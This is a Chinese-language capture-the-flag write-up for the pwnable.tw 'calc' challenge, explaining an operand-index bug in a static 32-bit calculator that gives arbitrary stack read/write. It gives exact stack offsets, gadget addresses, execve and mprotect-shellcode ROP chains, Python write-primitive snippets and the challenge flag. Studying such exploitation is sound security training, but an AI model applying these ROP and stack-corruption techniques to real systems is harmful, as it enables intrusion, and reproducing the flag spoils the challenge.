---
tags:
  - integer-underflow
  - stack-buffer-overflow
  - rop
  - static-binary
platform: pwnable.tw
points: 150
arch: i386
libc: static
relro: partial
canary: yes
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "算术表达式 token 索引中的整数下溢允许任意栈读写，从而可在返回地址处构造 ROP 链。"
proof-of-concept: no
---

# calc — pwnable.tw (150 分)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10100`
>
> Flag: `FLAG{C:\Windows\System32\calc.exe}`

## 挑战概述

这是一个静态链接的 32 位计算器程序，用于求值算术表达式。用户输入诸如 `1+2*3` 的表达式，程序打印结果。它支持 `+`、`-`、`*`、`/` 和 `%`。输入按行读取；空行会退出计算器。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO
  Stack:    Canary found
  NX:       NX enabled
  PIE:      No PIE               # fixed base 0x08048000
  Linking:  Statically linked     # no libc.so — all gadgets in binary
```

该二进制**未 strip**——`calc`、`parse_expr`、`eval`、`get_expr`、`init_pool` 等符号均可见。

## 架构

### `calc()` — 主计算循环

```asm
calc():
  sub  esp, 0x5b8
  canary = gs:0x14             // stack canary at ebp-0xc
  pool[0..0x161]               // operand pool at ebp-0x5a0 (int pool[0x162])
                               // pool[0] = count, pool[1..N] = operands
  input_buf[0x400]             // at ebp-0x40c

  loop:
    bzero(input_buf, 0x400)
    if (!get_expr(input_buf, 0x400)) return
    init_pool(pool)            // pool[0] = 0
    if (parse_expr(input_buf, pool))
      printf("%d\n", pool[pool[0]])   // print top of operand stack
```

### `parse_expr(expr, pool)` — 表达式解析器

逐字符遍历表达式字符串。遇到数字序列时，会对其调用 `atoi()` 并将值压入操作数池。遇到运算符（`+`、`-`、`*`、`/`、`%`）时，调用 `eval(pool, op)` 对栈顶两个操作数进行归约。

**关键代码路径**——当解析到一个数字时：

```c
num = atoi(token);
if (num > 0) {           // <-- BUG: skips push when num == 0
    pool[0]++;
    pool[pool[0]] = num;  // push operand
}
```

### `eval(pool, op)` — 运算符求值

从池中取出栈顶两个操作数，应用运算符，保存结果，并递减计数：

```c
// For '+':
pool[pool[0]-2] = pool[pool[0]-2] + pool[pool[0]-1];
pool[0]--;    // pop one operand
```

所有运算符的等价伪代码——`eval` 访问 `pool[pool[0]-2]` 和 `pool[pool[0]-1]`，将它们组合，存回 `pool[pool[0]-2]`，然后递减 `pool[0]`。

## 漏洞

### V1 — 通过零值数字操纵操作数池索引（主要漏洞，可利用）

**根本原因：** 当 `atoi()` 返回 0（例如来自 token `"00"`）时，`parse_expr` **不会**向池中压入值，但 `eval` 仍然会针对 `pool[pool[0]-1]` 和 `pool[pool[0]-2]` 执行运算符。这种不匹配使得池索引（`pool[0]`）变为**负数**（或被驱动为任意值），从而能够相对于池基址对任意栈偏移进行读写。

```c
// parse_expr — the zero-push bug
num = atoi(substring);
if (num > 0) {         // 0 is NOT pushed — pool[0] stays the same
    pool[0]++;
    pool[pool[0]] = num;
}
// ... then eval() is called, which does pool[0]-- regardless
```

**为何重要：** 池位于 `calc()` 的栈上，地址为 `ebp - 0x5a0`。通过操纵 `pool[0]`，我们可以让 `eval` 读写 `pool[pool[0] - 1]`，该地址可解析为任意栈地址——包括 `calc()` 的**保存的返回地址**乃至更远处。

**触发方式——读取栈槽位：**

发送 `+N`（其中 N 为正整数）会导致：
1. `atoi("N")` → 将 N 压入池 → `pool[0] = 1`，`pool[1] = N`
2. 没有更多操作数/运算符 → `printf("%d\n", pool[pool[0]])` → 打印 `pool[1]` = N

但使用适当的表达式结构发送 `+360` 会使 `eval` 计算 `pool[pool[0]-2] + pool[pool[0]-1]`，其中索引会把我们带到保存的 EBP/EIP 区域。结果会被打印出来——从而**泄露栈上的值**。

**触发方式——写入栈槽位：**

发送 `+361+<value>` 会使 eval 将 `pool[360] + <value>` 写回 `pool[360]`，即 `calc()` 保存的返回地址。通过先读取当前值并计算所需差值，我们可以将其设为任意目标值。

### 关键偏移

池位于 `ebp - 0x5a0`，而保存的返回地址位于 `ebp + 4`：

```text
pool[0]   = ebp - 0x5a0          // operand count
pool[1]   = ebp - 0x59c          // first operand
...
pool[360] = ebp - 0x5a0 + 360*4 = ebp + 0x20  (saved EBP of calc)
pool[361] = ebp + 0x24           (saved EIP / return address of calc)
pool[362] = ebp + 0x28           (first ROP slot after return)
...
```

因此**索引 361** 就是 `calc()` 的返回地址。部分解法用 360 表示保存的 EBP，用 357 表示 canary。

### V2 — 栈 Canary 泄露

由于 canary 位于 `ebp - 0xc`，它对应池索引 `(0x5a0 - 0xc) / 4 = 357`。通过读取 `+357` 即可泄露 canary 值。不过，**大多数解法无需泄露或覆盖 canary**，因为它们从 pool[361] 开始（越过 canary 检查）写入 ROP 链——`calc()` 会检查 canary，但如果我们只从 pool[361] 往后写（返回地址及其之后），位于 `ebp-0xc` 的 canary 不会被触及。

## 利用路径

所有解法都利用 V1 从 `calc()` 的返回地址开始将 ROP 链写入栈中。它们在 syscall 方案和所用 ROP gadget 上各有不同。

---

### 路径 A — `execve("/bin/sh", 0, 0)`（经由 `int 0x80` ROP 链）

**使用者：** 绝大多数解法（约 80%+）

由于该二进制是**静态链接**的，它包含丰富的 ROP gadget 集合。标准做法：

1. **将 "/bin/sh" 写到某处：** 要么写在栈上（在 ROP 链之后的已知偏移处），要么写入可写的 `.data`/`.bss` 段（使用 `mov [edx], eax ; ret` gadget）。

2. **为 `execve` syscall 设置寄存器：**
   - `eax = 0xb`（`execve` 的 syscall 号）
   - `ebx = pointer to "/bin/sh"`
   - `ecx = 0`（或指向 argv 数组的指针）
   - `edx = 0`（envp）

3. **触发 `int 0x80`。**

4. **退出计算器**：发送一个空行，这会使 `calc()` 返回 → ROP 链开始执行。

**常用 gadget：**

```python
pop_eax     = 0x0805c34b   # pop eax ; ret
pop_edx     = 0x080701aa   # pop edx ; ret
pop_ecx_ebx = 0x080701d1   # pop ecx ; pop ebx ; ret
pop_edx_ecx_ebx = 0x080701d0  # pop edx ; pop ecx ; pop ebx ; ret
int_0x80    = 0x08049a21   # int 0x80
mov_mem_eax = 0x0809b30d   # mov dword ptr [edx], eax ; ret
xor_eax     = 0x080550d0   # xor eax, eax ; ret
inc_eax     = 0x0807cb7f   # inc eax ; ret
```

**子变体 A1 — 将 "/bin/sh" 写入 .data，然后 execve：**

将 "/bin//sh" 写入 `.data`（0x080ec060），使用的 gadget 链为 `pop edx; ret` + `pop eax; ret` + `mov [edx], eax; ret`。然后设置寄存器并调用 `int 0x80`。这是 ROPgadget `--ropchain` 的输出，也是大多数解法采用的方式。

**子变体 A2 — 直接将 "/bin/sh" 写到栈上：**

在已知栈偏移处（例如 pool[369-370]）放置 "/bin/sh\0"，并让 `ebx` 指向它。这需要先泄露栈地址（通过读取 pool[360] 获取保存的 EBP）。

**子变体 A3 — 使用 `inc eax` 构造 syscall 号：**

不使用 `pop eax; 0xb`，而是先执行 `xor eax, eax; ret`，再执行 11 次 `inc eax; ret` 以避免较大的立即数。

---

### 路径 B — `mprotect` + `read` → 执行 Shellcode

**使用者：** 解法 1172、1236、1351、1387、1428、10178

1. **用 ROP 调用 `mprotect(bss_page, 0x1000, 7)`** — 使 BSS/data 页可执行。
2. **用 ROP 调用 `read(0, bss_addr, size)`** — 从 stdin 读取 shellcode 到现已可执行的页面中。
3. **将执行流转向 BSS** — 通过 `pop esp; ret` 或 `jmp bss`。
4. **把 shellcode 作为第二阶段 payload 发送**。

```python
# Typical layout
mprotect = 0x0806f1f0
read     = 0x0806e6d0
pppr     = 0x080701a8    # pop esi; pop ebx; pop edx; ret (to clean args)
bss      = 0x080ed000    # page-aligned BSS
```

---

### 路径 C — 单表达式利用（无需逐槽写入）

**使用者：** 解法 1155、1200、11540、10178

不针对每个 ROP 槽位发送一个表达式，而是构造一个**单条长表达式**，一次性写入整条 ROP 链。这利用了以下事实：`%`（取模）或 `*`（乘法）运算符结合操作数索引操纵，可以精确地定位数值。

技巧：
- **`+N%00` 技巧：** `+N%00` 求值为 `pool[current_idx] % 0`，但由于 `atoi("00") = 0` 不会压栈，`eval` 会作用于池中已有的 entry，从而实际递减索引。重复此操作即可在池中“向后走”。
- **单行链编码：** 使用 `+val1*1+val2*1+...` 模式将整条 ROP 链表示为单个算术表达式。

---

### 路径 D — 栈转向到更深的 ROP

**使用者：** 解法 100

1. **泄露栈地址**：通过 `+360`（保存的 EBP）。
2. **在栈较深处写入一条较长的 ROP 链**（偏移 516/4 = 129+ 处）。
3. **写入栈转向**（`xchg eax, esp; ret`）到返回地址处，将执行流重定向到深层的链。

## 写原语细节

所有解法都需要向特定的池索引写入 32 位值。主要技术如下：

### 技术 1 — 先读后算差值（最常见）

```python
# Read current value at pool[idx]
sendline("+{idx}")
old = int(recvline())
# Write desired value
delta = desired - old
sendline("+{idx}+{delta}" if delta >= 0 else "+{idx}{delta}")
```

### 技术 2 — 先清零再设置

```python
# Zero the slot first using division
sendline("*{idx}/{MAX_INT}")  # pool[idx] * MAX_INT / MAX_INT ≈ 0
sendline("*{idx}/{MAX_INT}")  # repeat to ensure zero
sendline("*{idx}+{value}")    # then add desired value
```

### 技术 3 — 直接加法（当从已知的零开始时）

```python
sendline("+{idx}+{value}")    # works when pool[idx] starts at 0
```

## 利用原语汇总

| 原语 | 机制 | 可靠性 |
|-----------|-----------|-------------|
| 任意栈读 | 构造索引的 `+N` → `printf` 输出 | 确定性 |
| 任意栈写 | 读取后使用 `+N+delta` / `+N-delta` | 确定性 |
| 栈 Canary 泄露 | 读取 pool[357] | 确定性（通常不需要） |
| 保存的 EBP 泄露 | 读取 pool[360] | 确定性 |
| 代码执行 | ROP 链位于 pool[361+] → `calc` 返回时进入 | 确定性 |

## 关键 Gadget（位于该静态二进制中）

```python
pop_eax_ret          = 0x0805c34b
pop_ebx_ret          = 0x080481d1
pop_ecx_ebx_ret      = 0x080701d1
pop_edx_ret          = 0x080701aa
pop_edx_ecx_ebx_ret  = 0x080701d0
xor_eax_ret          = 0x080550d0
inc_eax_ret          = 0x0807cb7f
mov_edx_eax_ret      = 0x0809b30d   # mov [edx], eax; ret
int_0x80             = 0x08049a21
int_0x80_ret         = 0x08070880   # int 0x80; ret

# For shellcode path
mprotect             = 0x0806f1f0
read                 = 0x0806e6d0
pop_esi_ebx_edx_ret  = 0x080701a8
pop_esp_ret          = 0x080bc4f6

# Writable sections
data_section         = 0x080ec060
bss_section          = 0x080ed000
```

## 解题 Write-up

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `exp.py` | A1 | 先清零再设置写入，经由 int 0x80 执行 execve | 参考 exploit |
| `138.md` | A2 | 栈上的 /bin/sh，泄露 EBP 获取地址 | Ruby；使用 xor edx gadget |
| `100.md` | D | 栈转向，深层栈中的 ROP | 先泄露栈地址 |
| `1140.md` | A1 | 通过有符号算术直接覆盖 | 写入绝对地址 |
| `1155.md` | A1 | 使用加差值的精简链 | 简短干净 |
| `1172.md` | B | mprotect + shellcode 注入 | 经典两阶段 |
| `1200.md` | C | 单条长表达式 | 单行内使用 `+val*val` 编码 |
| `1220.md` | A2 | 泄露 EBP，在栈上放置 /bin/sh | 先读后算差值写入 |
| `1225.md` | A1 | `*idx%val` 写原语 | ROPgadget --ropchain 输出 |
| `1236.md` | B | mprotect + read + shellcode | 标准两阶段 |
| `1259.md` | A2 | 栈上 /bin/sh，泄露 EBP | 使用 xor_ecx/xor_edx gadget |
| `1303.md` | A1 | ROPgadget 链，读差值写入 | 干净的实现 |
| `1351.md` | B | mprotect + read → shellcode | 极简 |
| `1387.md` | A2 | autorop + 栈泄露 | 使用 autorop 库 |
| `1428.md` | B | mprotect + 栈上 shellcode | 将 shellcode 写为整数 |
| `10068.md` | A2 | 泄露 EBP，栈上 /bin/sh | pop_eax + pop_dcb + int80 |
| `10115.md` | A2 | canary + EBP 泄露，BSS 中的 /bin/sh | 通过 ROP 写入 BSS |
| `10178.md` | C | 通过 `%1` 链实现单表达式 | 一次性发送整条链 |
| `10302.md` | A2 | 泄露 EBP，栈上 /bin/sh | 小心处理有符号算术 |
| `11540.md` | A1 | `*val` 编码，两阶段（read） | 通过乘法写入链 |
| `12245.md` | A1 | ROPgadget 链，.data 中的 /bin/sh | 带解释的中文 write-up |
| `13484.md` | A2 | 在 pool 中写入 /bin/sh，计算 ebx | 干净的读差值方案 |
| `13757.md` | A1 | 自动化链生成器 | 基于 ROPgadget |
| `14605.md` | A1 | 原样使用 ROPgadget 链 | 标准做法 |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的 exploit 脚本（先清零再设置 + execve ROP） |
| `desc.txt` | 挑战描述 |
| `artifacts/calc` | 原始挑战二进制（i386、静态、未 strip） |
| `solution/*.md` | 社区 write-up（196 篇解法） |
